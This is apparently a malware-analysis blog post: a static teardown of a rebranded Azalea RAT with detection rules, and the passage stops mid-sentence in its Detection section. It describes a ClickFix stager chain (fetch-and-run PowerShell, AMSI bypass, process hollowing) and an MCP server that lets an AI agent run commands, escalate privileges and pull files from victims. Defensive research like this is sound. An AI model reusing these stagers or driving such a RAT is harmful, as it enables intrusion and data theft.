---
title: "Dead Hand: an AI-operable Azalea RAT, pulled off its own open build server"
pubDatetime: 2026-12-26T00:00:00Z
description: "A static teardown of EmC2, one operator's rebrand of the commercial Azalea RAT / AzaleaControl MaaS, recovered from its own exposed build server. The part I hadn't seen before: a controller-side MCP server that exposes fleet-operation tools to an AI model. Dead Hand is my working label for this activity."
tags: ["malware-analysis","dotnet","rat","c2","clickfix","mcp","threat-hunting"]
---

## Summary

**The server.** An open directory on `hxxp://91.92.33[.]129:8080/` had the whole build-and-control
environment of a .NET/WPF RAT sitting in the open: the live controller, its TLS private key, agent
builds, client debug logs, a stealer-dump database, and a separate workshop of build-and-test files.
The operator calls it EmC2.

**The malware.** EmC2 is not a new family. It is one operator's skin-deep rebrand of the commercial
Azalea RAT (the AzaleaControl MaaS, documented by Rubrik Zero Labs and Point Wild, sold at
`azaleacontrol[.]biz`). The old name is still all over the binary: UTF-16 `Azalea` strings, BAML/XAML
pack URIs like `/Azalea.Client;V1.13.3;component/…`, and the vendor's own backend domains. Defender
calls the controller `Trojan:MSIL/AzaleaRat`.

**The new part.** The controller embeds an MCP (Model Context Protocol) server that hands 13
agent-control tools to an external AI agent: list victims, run commands, escalate, exfiltrate. I
couldn't find a controller-side MCP plane in any public Azalea write-up, and it carries none of the
vendor's obfuscation, so I read it as this operator's own addition. There is prior art for commodity
RATs touching AI, but it sits on the victim side; this sits on the operator's console, exposing
fleet-operation tools. I call the operation **Dead Hand**, after the Soviet system built to fire with no human hand on
the trigger. The label is for what the controller is built to allow, a model on the trigger rather than
a person at the keyboard, not for a confirmed AI-run intrusion: I could not establish one from what I
recovered (see below). I use it only as a working label for the activity; it names no tracked group and
makes no attribution claim.

**The verdict.** Malicious, no question. The controller includes a ClickFix stager generator, and
separate infrastructure tied to the operator served a Japanese-language lure ZIP. I did not recover an
artifact proving that ZIP was delivered through ClickFix. The stealer database I pulled back looks like
the operator's own self-test, so I treat the victim count as unproven.

> **Collection and handling.** I found the host through a FOFA sweep for exposed C2-style listeners;
> urlscan showed `91.92.33[.]129:8080` still answering HTTP 200 on **24 December 2026**. Over 24–26
> December I captured directory listings for `/`, `/certs/`, `/dl/` and `/plugins/`, and pulled back
> `EmC2Client.dll/.exe/.pdb`, the plugin `manifest.json`, agent sidecars (`*.runtimeconfig.json`,
> `client_config.json`), about 15 MB of `dlg*.txt` debug logs, and the `clean_agents5.db` stealer
> database. I fetched the operator's agent binaries too, but Windows Defender quarantined them on write
> (`Trojan:MSIL/AzaleaRat`), so none ran and I kept none. **Everything below is static** (ILSpy, a
> PE/.NET resource extractor, string and log mining). I did **not** enumerate the linked `recv/`,
> `stealer/`, `win-x64/` or `wwwroot/` directories: re-fetching live attacker infrastructure is active
> contact. All IOCs are defanged.

## Introduction

What made this host worth a full teardown wasn't the listing. It was that the operator had left the
controller's own source-built binary, its TLS private key, and the debug logs from the sessions that
drove it.

The server is really two directories doing two jobs. The web root (`/`) is the running C2. `/dl/` is a
separate workshop, roughly 460 files (from the captured listing) of build scripts, throwaway lab
agents, an MCP test harness, SOCKS tunnelers, HVNC probes, and a hand-picked set of
privilege-escalation PoCs. One directory runs EmC2; the other builds and rehearses it.

| Path | What it is |
|---|---|
| `/` (web root) | Running C2: `EmC2Client.dll/.exe/.pdb`, `emc2-server.pfx`, `license.lic`, `agent_*.exe` builds, `dlg*.txt` logs, `Stealer_Cookies_*.csv` |
| `/plugins/` | 30 encrypted `.bin` modules (29 manifest plugins + `agent.bin` build template) + `manifest.json` |
| `/certs/` | `server.pfx` |
| `/dl/` | ~460-file workshop: build scripts, lab agents, MCP harness, tunnelers, LPE PoCs, 5× stealer-dump DBs |
| `recv/`, `stealer/`, `win-x64/`, `wwwroot/` | Linked, not enumerated (would be active contact) |

![EmC2 open directory listing on port 8080](/assets/images/blog3/00-opendir-listing.png)
*The open directory: the live controller, its TLS key, plugins and build output, served without auth.*

---

## Architecture at a glance

Before the decompiled detail, here is how the pieces fit. An external AI agent drives the EmC2 console
over a loopback MCP channel. The console builds and crypts agents, and tasks the production C2 that
infected endpoints beacon to. Solid arrows are things I observed on the recovered files; dashed arrows
are inferred or low-confidence (the ClickFix-to-Japan delivery link, and whether a real victim fleet was
ever driven from this build).

![EmC2 / Dead Hand architecture: an AI agent driving the EmC2 console over loopback MCP, the build and crypter pipeline, and the production C2 that endpoints beacon to](/assets/images/blog3/11-architecture.svg)
*Control plane (AI agent to MCP to console), build and delivery path, and the production C2. Defanged.*

---

## The controller binary

The console ships as a published .NET app, so two files matter. `EmC2Client.exe` is a native C++
apphost bootstrapper, not the code. `EmC2Client.dll` is the managed assembly, about 13 MB and ~4,300
types by ILSpy's metadata, and it is the real target. Load the `.exe` in dnSpy and you see only native
PE sections; Detect It Easy confirms it is just the .NET Core loader.

![Detect It Easy: EmC2Client.exe is a C++ .NET Core loader](/assets/images/blog3/03-die-exe-dotnet-loader.png)
*The `.exe` is the loader (`C++ … .NET Core (Loader)`); the logic lives in `EmC2Client.dll`.*

- **File:** `EmC2Client.dll`, a .NET assembly (PE32+ / x64), WPF (`Wpf.Ui`, `CommunityToolkit.Mvvm`)
- **Size:** 13,089,792 bytes · **SHA-256:** `76d59d89e7d212b982e9d1a56e3262cfae6055e0b91af25d289856a327945566` · **MVID:** `a1125387-…`

The client is name-obfuscated (fields like `contextDecider`, `MovePassiveValue` are junk), so the
`.pdb` resolves tokens but you rename as you go. The architecture map is the dependency-injection
composition root: the `App` holds a static `IServiceProvider` whose registrations, cross-checked
against the client's own `dlg.txt` startup log, resolve to:

| Namespace | Responsibility |
|---|---|
| `EmC2.Client.Presentation.*` | WPF UI |
| `EmC2.Client.Core.Services.Builder(.CryptPool)` | agent **build + crypter** pipeline |
| `EmC2.Server.Core` / `.Data` | embedded C2 server |
| `EmC2.Client.Core.Infrastructure.Plugins` | plugin loader |
| `EmC2.Obfuscation(.SelfCheck)` | agent obfuscation + anti-tamper |
| `EmC2.Licensing` | plan / subscription gating |
| `EmC2.Networking` / `EmC2.Comms` | transport |
| **`EmC2.Client.Mcp`** | **AI-agent (MCP) control plane** |

---

## The MCP control plane: an AI-operable RAT

The thing that kept me digging lives in `EmC2.Client.Mcp.McpServerHost`: a hand-rolled JSON-RPC MCP
server. This namespace has no counterpart in any public Azalea write-up. Its code carries none of the
vendor's obfuscation fingerprints (the junk identifiers and hex-XOR constants that fill the
builder/crypter types), and it wires straight to the operator's own autotest sink
(`91.92.33[.]129:9922`, `RunAutoTest*`). So my read is that the MCP plane is this operator's addition to
the cracked Azalea build, not a vendor feature. Its async methods lay out a standard MCP request loop:

```
AcceptLoop  →  HandleContextAsync  →  ProcessRpcAsync  →  ExecuteToolAsync  →  Tool*
```

It exposes **13 agent-control tools** to an external LLM:

| MCP tool | Action |
|---|---|
| `ToolListAgents` / `ToolGetAgent` | enumerate / inspect victims |
| `ToolRunCommand` + `AgentShellRunner.RunAsync` / `RawAgentCommandAsync` | execute commands on a victim |
| `ToolRunPrivEsc` | run privilege escalation |
| `ToolUploadFile` / `ToolDownloadFile` | file transfer |
| `ToolListProcesses` / `ToolListDir` | host recon |
| `ToolStartListener` / `ToolStopListener` / `ToolListListeners` | manage C2 listeners |
| `ToolKillAgent`, `ToolBackendInfo` | lifecycle / status |

![ILSpy: McpServerHost.ExecuteToolAsync dispatching MCP tool calls](/assets/images/blog3/05-mcp-executetool.png)
*`McpServerHost.ExecuteToolAsync`: the controller's MCP dispatcher routing tool calls to agent actions.*

![ILSpy: ToolRunCommand / RawAgentCommandAsync executing on the selected agent](/assets/images/blog3/06-mcp-toolruncommand.png)
*`ToolRunCommand → RawAgentCommandAsync`: an MCP tool that runs an operator-supplied command on a chosen victim.*

The transport is a loopback-only `HttpListener` JSON-RPC endpoint
(`httpListener.Prefixes.Add("http://127.0.0.1:" + port + "/")`, route `POST /mcp`, `GET /health`).
`PickPort()` tries a hard-coded default of **39711** first and only falls back to a random loopback port
if that bind fails. There is
no authentication check in `HandleContextAsync` and no OpenAI or Anthropic SDK embedded. The model runs
as a separate local MCP client on the console box (or over a tunnel) and connects in; it isn't exposed
to the network. In plain terms: the architecture lets the operator point an AI agent at EmC2 and have it
task agents through these tools without a person at the keyboard. Whether that was done against a real victim fleet is a separate question (below).

`BuildTools()` registers the tools with the exact natural-language descriptions and JSON schemas the
model receives. Abridged from the decompiled source; the description strings are verbatim, the
argument layout and the trailing comment are mine:

```csharp
ToolDef("list_agents",  "List C2 agents (implants) known to EMC2. Returns id, hostname, username, os, arch, status, ip, last_seen.", ...);
ToolDef("run_command",  "Run a shell command on an agent and wait for completion. Returns exit_code and combined output.", ...);
ToolDef("upload_file",  "Upload a local file (local_path) or base64 content to the remote agent.", ...);
ToolDef("download_file","Download a file from the remote agent to the C2 machine ...", ...);
ToolDef("run_privesc",  "Run an EmC2 privilege-escalation menu action on an agent ...",
        key: ICMLuaUtil, BadPotato, GetSystemService, GetSystemTaskScheduler,
             CVE202426229, CVE202430088, CVE202435250, GenericPrivEscRedSun,
             CVE202562215, CVE202438193, CVE202640369, CVE202681963);   // more CVEs than the plugin manifest
ToolDef("kill_agent", "Terminate (ExitAgent) an agent; force=true also removes it ...", ...);
ToolDef("start_listener","Start (or add) an EMC2 C2 listener endpoint.", lport required);
// + stop_listener, get_agent, list_processes, list_dir, list_listeners, backend_info
```

`run_privesc` lists escalation keys that aren't all in the plugin manifest, including recent,
actively-exploited LPEs. All four resolve to published Microsoft CVEs: `CVE-2024-38193` (AFD WinSock)
and `CVE-2025-62215` (Windows Kernel race, on CISA KEV since Nov 2025), plus `CVE-2026-40369` (Windows
Kernel elevation of privilege, May 2026 Patch Tuesday) and `CVE-2026-81963` (Windows Update Stack
elevation of privilege, added to CISA KEV in September 2026). Their presence in the `run_privesc` schema
shows the controller references these CVEs; it is not evidence that matching exploit code was recovered
or executed. The only privilege-escalation PoCs actually present in `/dl/` are the older `KernelExploits`
set (`CVE-2024-26229` / `30088` / `35250`).

**Prior art, and what's actually new.** The idea of a commodity RAT touching AI isn't itself new. In
December 2026 Zscaler ThreatLabz reported a **BTMOB** (Android MaaS RAT) sample whose C2 hands back the
address of an attacker-run MCP service, which the implant then queries for available AI models and
skills. But that is AI tooling on the *victim/agent* side. What I haven't seen before is the MCP server
on the *controller*, on a deployed Windows commodity RAT, exposing fleet-operation tools so a model can
list, task, escalate and pull files from agents on its own. The closest public work I found, Vectra AI's MCP-based agentic C2 research (arXiv 2511.15998), is a
research design, not a deployed criminal build. Whether a real victim fleet was ever driven this way is a separate question I can't
settle from what I recovered (see *Infrastructure and attribution*).

The `dlg*.txt` debug logs (rotated, enabled by `debug.flag`) reference hundreds of
machine-generated `probe_*/lab_*/ui_*/cq_*.ps1` scripts from the operator's sessions. One script in
`/dl/` shows the operator scripting against the plane, not just shipping it: `agentlist.ps1` POSTs
`tools/call → list_agents` to `hxxp://127.0.0[.]1:39711/mcp` (the default port above) with no auth
header and writes the active agents to `C:\emc2\mcp_agents_out.txt`. I did not recover that output
file, so this shows the client was written to call the plane, not what it returned.

The same logs also record the operator pulling AI system-prompt files (`CLAUDE.md`, `haiku5.5.md`,
`Gemini-4-Argon.md`) from gofile, next to vx-underground material. That fits an operator who works
through AI agents, but it is interest in AI tooling, not proof a model drove a real intrusion.

---

## C2 communications

Agents speak MessagePack over TLS, with an extra AES layer:

- `SslStream` / `X509Certificate2`: TLS (self-signed cert `CN=WIN-PNVD3SAON7A`)
- `MessagePackSerializer` (`EmC2.AgentDeps.MsgPack.dll`): wire format
- `AesKeyBase64` / `AesIVBase64` symmetric layer; `RSASignaturePadding` for signing
- Embedded server ports `8443` (TLS C2), `8080` (HTTP), `58321` (non-TLS)

The builder bakes the C2 endpoint into each agent via `IAgentAssemblyPatcher.InjectConfigurationString`
(`serverHost`, `serverPort`, `agentGuid`, `buildId`, execution `Mutex`). That is how the production C2
`172.93.215[.]222:8443`, seen in the operator's `!build:172.93.215[.]222:8443` scripts, gets embedded.
Two hosts therefore show a `:8443` TLS C2 but play different roles: `91.92.33[.]129:8443` is the
controller's own embedded server on the build-and-test console (the open directory), while
`172.93.215[.]222:8443` is the separate production endpoint stamped into deployed agents. A victim would
beacon to the latter, not the console.

The agent builds didn't survive (Defender quarantined them), but their sidecars did.
`agent_*.runtimeconfig.json` targets .NET 10 (`Microsoft.NETCore.App 10.0.0`), and `client_config.json`
confirms the port triad and exposes a `cryptoClipperPatterns` field (`null` in the recovered config):
the schema for a crypto-clipper that swaps wallet addresses on the clipboard. Separately,
`dl/UnwrapAsSystem.cs` (class `EmC2Key`) runs inside a SYSTEM PowerShell and unwraps Chrome's app-bound
encryption key (DPAPI machine → DPAPI user → CNG `Google Chromekey1/2` → XOR → AES-256-GCM, mirroring
`chrome/elevation_service/elevator.cc`). This recovered workshop helper is built to beat Chrome v20
app-bound cookie and password protection. Whether the deployed `Stealer` plugin actually calls it I
could not verify, since its `.bin` wasn't recovered; the 275 cookies in the recovered dump fit app-bound
theft, but the link between this helper and that dump is inferred. The wire trace `msgtap.log` (24,749 frames) is dominated by
`cmd 11000`/`11010` (around 20k frames; these ids appear in the HVNC test's log filter, so medium
confidence they're HVNC streams) and `9000–9004` (command and shell).

---

## Build pipeline, crypter and crypter-as-a-service

`AgentBuildPipelineService` orchestrates build → patch config → embed plugins/deps → obfuscate
(`EmC2Obfuscator` / `ObfuscatorNetFramework.exe`) → crypt → pre-generated crypt pool. The
`EmC2.Obfuscation.SelfCheck` namespace provides *"method survival tests for obfuscated plugins"*
(runtime anti-tamper), which is why stock de4dot only partially cleans EmC2 agents.

![ILSpy: AgentAssemblyPatcher.InjectConfigurationString baking in the C2 host/port/GUID](/assets/images/blog3/08-builder-assemblypatcher.png)
*`AgentAssemblyPatcher.InjectConfigurationString`: the builder stamps the C2 host/port/GUID into each agent.*

Crypting is outsourced, not just done locally. `UploadAgentAsync` logs *"Submitting build to Xerocrypt"*
and posts to `hxxps://2cme[.]tpyrcorex[.]com/k5vnuy1crgda/v1/crypt` (UA `EmC2/1.0`), authenticated with
a hard-coded `Authorization: Bearer` token baked into the DLL (value withheld). The vendor path runs in
parallel against `azaleacontrol[.]biz/api/crypt/…` with its own `authKey`, plus `/api/auth/account` and
`/api/auth/withdraw` (credit/balance) endpoints. So every "FUD" build leaves a row in a third-party
crypter's logs, and the embedded token ties each build to one crypter account.

Passive RDAP (2026-12-25): `tpyrcorex[.]com` was registered 2026-12-21 through NiceNIC behind Cloudflare,
registrant redacted, no public site, so the crypt-service operator stays unidentified. "Xerocrypt" is
only the label in the malware's log strings (the domain is "xerocrypt" reversed) and has nothing to do
with the benign 2012 hobby project of the same name. The vendor domain `azaleacontrol[.]biz` was
registered 2025-12-09 via Cloudflare Registrar.

---

## Stager generation: ClickFix is a built-in feature

EmC2 doesn't just imply ClickFix delivery; it generates it. The embedded `StagerDefinitions` resources
define 8 stager families:

```
winr_powershell · lnk_curl · lnk_fileless · vbs · bat
mshta_direct · mshta_scheduledtask_schtasks · mshta_scheduledtask_cmdlets
```

`winr_powershell` is the literal Win+R, paste-PowerShell ClickFix technique, and the composition wires
in a fake-verification decoy that pushes the real command off-screen in the Run box:

```yaml
# winr_powershell.yaml (abridged; full set linked below)
- id: verificationTokenText
  default: "Verification Token: **************************************"   # decoy pushes real cmd off-screen
chain:                   # three-stage
  stage1: irm serverUrl/{amsiBypassGuid}, URL split head/tail to evade detection
  amsi:   amsibypass.ps1 (+ fake_progress if useFakeVerification), obfuscator: powershell-full
  stage2: fetch serverUrl/{agentGuid} → window_hide + AES-decrypt + transactedhollow + watchdog
output:
  template: 'powershell -c "{stage1}" {verificationTokenText}'            # the exact Run-dialog paste
```

The `powershell-full` obfuscator applies variable renaming, single-char vars, 2–3 char string
splitting and comment noise, so every generated lure comes out looking different. Supporting code
confirms each stage: `FakeVerificationSettings` / `PasteFromClipboard` (the ClickFix lure),
`PatchAmsiScanBuffer` / `GenerateAmsiBypassStage` (AMSI patch with URL split), *"Injects into a newly
launched svchost process"* and *"Starts cryptocurrency miner using transacted hollowing"* (injection),
and a process watchdog that relaunches the stager if it crashes.

I extracted all 8 stager YAMLs verbatim from the DLL's embedded resources. One caveat worth stating
plainly: the victim-pasted one-liner was **not** present on the open directory. It is reconstructable
only from this generator, so "ClickFix is built in" is observed, but a captured live paste is not.

→ **[Full extracted stager definitions (all 8, YAML)](/assets/artifacts/blog3/emc2-stager-definitions.yaml)**

---

## The plugin system

Plugins are encrypted `.bin` modules loaded against `manifest.json`, which tiers each by `MinPlan`
(subscription gate). From the agent's own manifest (the ground-truth figure, read without executing
anything): **29 plugins, 53 distinct command types**, Plan 0 (core stager) through Plan 3 (top tier).
On disk `/plugins/` holds one `.bin` more, `agent.bin`, the base agent template the build pipeline
stamps into every build; it isn't in the manifest, so the on-disk split is 29 plugins plus one
template. `Stealer.emc2.bin` is just `patch_plugins.ps1` renaming the stock `Stealer.bin`.

The Plan 3 tier is where the damage sits: `CredentialDump` (SAM/DPAPI/**DCSync**/fake-login),
`KernelExploits` (CVE-2024-26229/30088/35250), `AntivirusKiller` (Defender off), `Rootkit` (hides agent
process and binary), `LateralMovement`, `NetworkScan`, shellcode/reflective-DLL injectors and `LogWipe`.
Plan 2 adds `Stealer`, `Miner` (xmrig via transacted hollowing) and an `AnyDesk` backdoor account; Plan
1 adds `HRDP` (hidden backdoor RDP). Stealer loot can be pushed over Discord webhook / Telegram bot
(`PostToDiscordAsync` / `PostToTelegramAsync`) in addition to the TLS C2.

![ILSpy: CredentialDump command handler (SAM / DPAPI / DCSync / fake-login)](/assets/images/blog3/10-credentialdump-handler.png)
*The `CredentialDump` handler dispatching cmd types 16000/16006. The actual dump logic lives in the encrypted `CredentialDump.bin`, which I did not recover.*

These client-side classes issue commands and parse results; the stealer and credential-dump
*implementations* live in the AES-encrypted `.bin` plugins, which I didn't recover (Defender blocks
writing them; re-fetching the opendir would be active contact), so their internals stay a VM-only task.

→ **[Full 29-plugin / 53-command inventory](/assets/artifacts/blog3/emc2-plugin-command-inventory.md)**

---

## Licensing: a commercial product, run cracked

`EmC2.Licensing` implements online validation (`ValidateLicenseOnlineAsync`, `ActivateLicenseAsync`,
`GetAllowedPlans`). But the host's `license.lic` reads `EmC2-OFFLINE-RELEASE`, and the client was built
from a decompiled path (`…\work\decomp\EmC2.Client…`) with a `BuilderWindowLicensingChecker`. So I read
this as a license-bypassed, cracked copy (high confidence, on the offline-release license and the
decompiled build path; I did not isolate the bypass code itself). They're a user of EmC2, not its author.

---

## Operator tradecraft: inside the workshop

`/dl/` is where the tradecraft shows. Its ~460 files are build scripts (`buildagent.ps1`,
`do_build.ps1`), a dozen throwaway lab agents, the MCP test harness (`mcp_test1-8.ps1`), SOCKS
tunnelers, HVNC probes, and the part I found most telling: a hand-picked LPE PoC arsenal dropped in as
loose EXEs: `GodPotato-NET4.exe`, `JuicyPotatoNG.exe`, `PrintSpoofer.exe`, `SweetPotato.exe`,
`TrustedHive_PoC.exe` and `UnwrapAsSystem.cs`. These are the real tools behind the abstract `GetSystem`
/ `LocalServiceToSystem` / `KernelExploits` plugins; the operator builds and tests them here before
they become `.bin` modules.

- **Persistence:** `installkey.ps1` drops an operator SSH key into `authorized_keys` +
  `administrators_authorized_keys`, enables `sshd`, and disables lock screen/sleep; `install_watchdog.ps1`
  creates scheduled task `emc2agentwatch` (every 1 min).
- **Evasion:** `setup.ps1` adds Defender exclusions for `C:\emc2`, `EmC2Client.exe`, `.bin`;
  `lab_rdp1337.ps1` moves Windows RDP from 3389 to **1337** (firewall rule "EmC2 RDP 1337").
- **Automation:** two more mechanisms sit beside the MCP harness. `cmd_push.ps1` fetches `cmd.txt` from
  the opendir, writes it to `C:\emc2\autotest.flag`, and the client's `RunAutoTest*` code executes it
  (`!build:…`, `!useagent:lab`, `!socks:1089`, `!stream:HVNC`), returning results to the `:9922` sink.
  `watch.ps1` polls `…:8080/task.txt` every 2 s and `iex`es any change. A captured stack trace carries a
  build path, `C:\Users\Administrator\Desktop\working\conv-12\work\decomp\…`, which I read
  (inference, medium confidence) as a numbered AI-conversation working directory holding the decompiled
  source the operator rebuilt.
- **OPSEC failures left on the dir:** the C2 TLS private key `emc2-server.pfx`, debug symbols
  `EmC2Client.pdb`, the operator SSH key, a stealer cookie export (`Stealer_Cookies_20261210_081650.csv`, provenance
  unproven, see the caveat below),
  and the agent database.

`boot.ps1`/`boot.cmd` on the dir are the operator's own install/autotest harness (they fetch
`client.zip` from `91.92.33[.]129:8080` and drive the console via `!dialogport`/`!agentsinfo`), not a
victim paste.

---

## Infrastructure and attribution

Passive triage of the hosts, plus mining about 15 MB of the client's own `dlg*.txt` debug logs, shows
the operator segregating infrastructure across clusters on three hosters, and it leaks a handful of
operator-side artifacts.

| Role | Host / domain | Hoster · ASN · country |
|---|---|---|
| Build / control console | `91.92.33[.]129` (open-dir :8080) | DEDIK Services · AS207043 · DE |
| Operator access + panel | `45.141.235[.]151:1337`, `93.152.220[.]184` (`main./easy.maxxxxx[.]co`) | DEDIK Services · AS207043 · NL |
| Production agent C2 | `172.93.215[.]222:8443` | DataWagon · AS27176 · US (reputed bulletproof) |
| Delivery / lure | `bluedolphin-ip[.]com` → `185.19.40[.]216` | 1337 Services GmbH · AS210558 |

The production C2 sits in DataWagon's `172.93.215[.]0/24`, whose sibling `172.93.215[.]118` is an
independently confirmed C2/botnet (16 TI sources, last seen 2026-12-21). `.118` also exposed its own
open directory on `:8088` (573 entries, urlscan 2026-12-15): a Linux `/tmp` staging box for a
SQLi/database-exfil operation with no EmC2, lure or cert marker, so I treat it as a possible separate
tenant of the same hoster, not as operator infrastructure (low). `.222` itself is still clean in
reputation, which fits a fresh node; it never appears in the logs because it's baked into builds via the
`!build:` default, not typed by hand. None of these hosts share a `/24`. What ties them to one operator
is reuse: DEDIK across the DE build box and the NL access/panel, a shared RIPE maintainer
(`mnt-bg-eurocrypt-1`), and the "MaxMine" persona running through `maxxxxx[.]co` and `maxxminer-*.exe`.
That is correlation, not `/24` membership.

The `dlg*.txt` logs show the operator's AI agent ingesting stealer databases and running SQL over
them, and at least one ingested dump is the operator's own test machine, which is where the
attribution leads come from:

- **Persona "MaxMine":** usernames `maxxmine` / `maxxxx`, emails `maxxmine@proton[.]me` and
  `jokiestpunt@proton[.]me`, build artifact `maxxminer-20261128-…exe`, test payloads on `temp[.]sh`.
- **Language tell:** the same box carries the username `testuotojas`, Lithuanian for "tester".
- **Operator origin:** the console repeatedly connects from `45.141.235[.]151` (Amsterdam, NL), a VPN or
  jump host.

**Lure infrastructure aimed at Japan.** The delivery host `bluedolphin-ip[.]com` was registered 2026-11-29
(NiceNIC, Cloudflare-fronted), a lookalike of the unrelated legitimate `bluedolphin.io`, with its TLS
cert minted in the same hour as registration. It served business-themed ZIPs with Japanese filenames,
the main one `広告運用シミュレーションテンプレート_2026.zip` ("Ad-Operation Simulation Template"), padded to
40 MB (SHA-256 `4eb69546…cfb18`). That size sits above the file-size cap of many automated sandboxes and
scanners, which would make them skip it rather than detonate it; whether the padding is deliberate
sandbox evasion or just a bloated installer I can't tell from the file alone. That is live, Japanese-themed
delivery infrastructure: it shows targeting of Japanese organizations, not any confirmed delivery or
compromise. As noted in the summary, I did not recover any artifact showing the Japan ZIP was produced
by the ClickFix generator, so delivery-by-ClickFix is unproven here (low confidence).

> **Victim-count caveat (stated once, in full).** The recovered stealer DB (`clean_agents5.db`) holds
> 119 stealer dumps across 21 agent GUIDs over a 7-day window (2026-12-09 to 12-16). But every
> machine-identity field (`SystemInfo`, `StoredComputerName`, `StoredUsername`) is blank, the only
> non-empty credentials are for `signup.live.com` and `account.proton.me` (operator test accounts), and
> the `Agents` table is empty. That is consistent with the operator's own serial self-test builds, not a
> confirmed victim fleet. I did not enumerate the linked `stealer/` loot directory, so the
> real-world footprint could be larger than what I recovered, and I treat the victim count and
> provenance as unproven throughout.

On attribution: `testuotojas` (Lithuanian) plus a Baltic-looking personal name in the RIPE admin contact for the
NL access host point loosely at a Baltic-region operator, but that contact is a provider/registrant record
that may be DEDIK-side (I am not naming the person), and a single username is a thin language tell. I put Baltic-region origin at
**low-medium** confidence. The whole attribution ("the EmC2/MaxMine operator") rests on an apparent
operator self-infection and falls short of a confirmed identity.

---

## MITRE ATT&CK

Techniques backed by a recovered artifact (plugin, command handler, script or log), not by inference.
The *Evidence* column marks how each row is grounded: `agent (declared)` is named in the plugin
manifest or a command handler, so a capability of the implant whose encrypted `.bin` I did not run;
`operator (artifact)` means a recovered workshop script, tool or PoC binary, i.e. operator-side tooling
rather than proof the technique ran against a victim; `unconfirmed` is a capability or lure whose
use against a real victim I could not establish. None of the rows below is backed by victim-execution
logs. IDs are current as of ATT&CK v20.2 (the v19/v20 restructure moved tool-tampering and log-clearing
to T1685 under the new Defense Impairment tactic).

| Tactic | Technique | Evidence | Grounding in EmC2 |
|---|---|---|---|
| Initial Access | T1566 Phishing | unconfirmed | `bluedolphin-ip[.]com` JP lure ZIPs + ClickFix lure domains establish lure infrastructure, not a proven phishing delivery |
| Execution | T1204.004 / .002 User Execution (ClickFix / malicious file) | unconfirmed | `winr_powershell` generator feature and lure ZIPs; no victim execution recovered |
| Execution | T1059.001 / .003 PowerShell / cmd | operator (artifact) | `boot.ps1`, `watch.ps1` (workshop scripts) |
| Persistence | T1053.005 Scheduled Task | operator (artifact) | `install_watchdog.ps1` creates `emc2agentwatch` (every 1 min) |
| Persistence | T1098.004 SSH `authorized_keys` (by analogy) | operator (artifact) | `installkey.ps1` drops the operator key into Windows OpenSSH; ATT&CK scopes T1098.004 to Linux/macOS/ESXi/cloud, not Windows, so this is an analogous mapping |
| Priv-Esc | T1134.001 Token impersonation/theft | operator (artifact) | Potato PoCs (`GodPotato`/`JuicyPotatoNG`/`PrintSpoofer`/`SweetPotato`) in `/dl/`; `run_privesc` MCP tool |
| Priv-Esc | T1068 Exploitation for priv-esc | operator (artifact) | `KernelExploits` PoCs (CVE-2024-26229/30088/35250) in `/dl/`; `run_privesc` CVE keys |
| Defense Impairment | T1685 Disable or modify tools | agent (declared) | `AntivirusKiller` plugin; `C:\emc2` Defender exclusion added by the operator `setup.ps1` |
| Defense Impairment | T1685.005 Clear Windows event logs | agent (declared) | `LogWipe` command handler (cmd 14500) |
| Defense Evasion | T1014 Rootkit | agent (declared) | `Rootkit` plugin (manifest-declared, `.bin` not recovered) |
| Defense Evasion | T1055 Process injection | agent (declared) | `InjectShellcode` plugin; `transactedhollow.ps1` is a workshop helper |
| Credential Access | T1003 OS credential dumping | agent (declared) | `CredentialDump` plugin (SAM/DPAPI/DCSync) |
| Credential Access | T1555.003 Browser credentials | operator (artifact) | `UnwrapAsSystem.cs` Chrome app-bound unwrap (workshop helper); the `Stealer` plugin is declared but its use of the helper is unverified |
| Discovery | T1046 / T1057 Network / process | agent (declared) | `NetworkScan` plugin; MCP `list_processes` |
| Lateral Movement | T1021.001 / T1569.002 RDP / service | agent (declared) | `HRDP`, `LateralMovement` (SCM) plugins |
| Collection | T1125 / T1123 Video / audio | agent (declared) | `WebcamCapture`, `RemoteAudio` plugins |
| C2 | T1573.001 Encrypted channel (symmetric) | agent (declared) | MsgPack+AES over TLS, from the build config |
| C2 | T1572 Protocol tunneling | operator (artifact) | SOCKS tunnelers in `/dl/` |
| Exfiltration | T1567.004 Exfil over webhook | agent (declared) | Discord webhook / Telegram bot (`PostToDiscordAsync` / `PostToTelegramAsync`) |
| Impact | T1496 Resource hijacking | agent (declared) | `Miner` plugin (xmrig) |

## Detection

**YARA (controller DLL, observed).** Eight atoms from `EmC2Client.dll` (`76d59d89…`), anchored on an
EmC2 namespace string plus two build markers; `$s3`/`$az` require `wide`:

```yara
rule EmC2_dotnet_c2_client
{
    meta:
        description = "EmC2 .NET/WPF C2 client (controller)"
        author = "Navneet Raj"
        reference = "hxxp://91.92.33[.]129:8080/"
        tlp = "CLEAR"
    strings:
        $ns1 = "EmC2.Client.Mcp.McpServerHost" ascii
        $ns2 = "EmC2.Client.Core.Services.Builder" ascii
        $s1  = "StagerDefinitions.fragments.powershell.fakeverification.ps1" ascii
        $s2  = "AgentAssemblyPatcher" ascii
        $s3  = "EmC2-OFFLINE-RELEASE" ascii wide
        $az  = "/Azalea.Client;V1.13.3;component" wide
        $s4  = "transactedhollow.ps1" ascii
        $lic = "BuilderWindowLicensingChecker" ascii
    condition:
        uint16(0) == 0x5A4D and ($ns1 or $ns2) and 2 of ($s1, $s2, $s3, $az, $s4, $lic)
}
```

**Host behaviours (Sigma-candidate logic, untested).** These are the operator's own setup scripts
(observed on the open directory), written up as hunt logic you could turn into Sigma rules. I have
**not** validated any of them against live telemetry or a running sample, so treat them as untested
starting points. On a victim the agent's `.bin` modules would drive equivalent behaviour, which I did
**not** decompile, so the victim-side mapping is inferred:

- **Scheduled task `emc2agentwatch`** running every minute (observed: `install_watchdog.ps1`). Hunt
  `schtasks`/Task Scheduler creates with a 1-minute trigger launching from `C:\emc2\` or `C:\agents\`.
- **Defender tampering** (observed: `setup.ps1`): exclusion paths added for `C:\emc2`, `EmC2Client.exe`
  and `.bin`. The durable signal is the exclusion itself in Windows Defender Operational **event 5007**
  (settings changed), which fires however the exclusion is set, including from inside a script.
  `Add-MpPreference -ExclusionPath` on a command line, or in PowerShell Script Block Logging (**4104**),
  catches only the direct-command path and misses `powershell -File setup.ps1`.
- **RDP port move to 1337** (observed: `lab_rdp1337.ps1`): `PortNumber` under the RDP-Tcp registry key
  changed off 3389, plus a firewall rule named "EmC2 RDP 1337".
- **SSH key drop** (observed: `installkey.ps1`): writes to `authorized_keys` /
  `administrators_authorized_keys` and enables `sshd` on a workstation that didn't run it before.
- **Loopback MCP on an operator workstation** (operator-side only): an unauthenticated `POST /mcp`
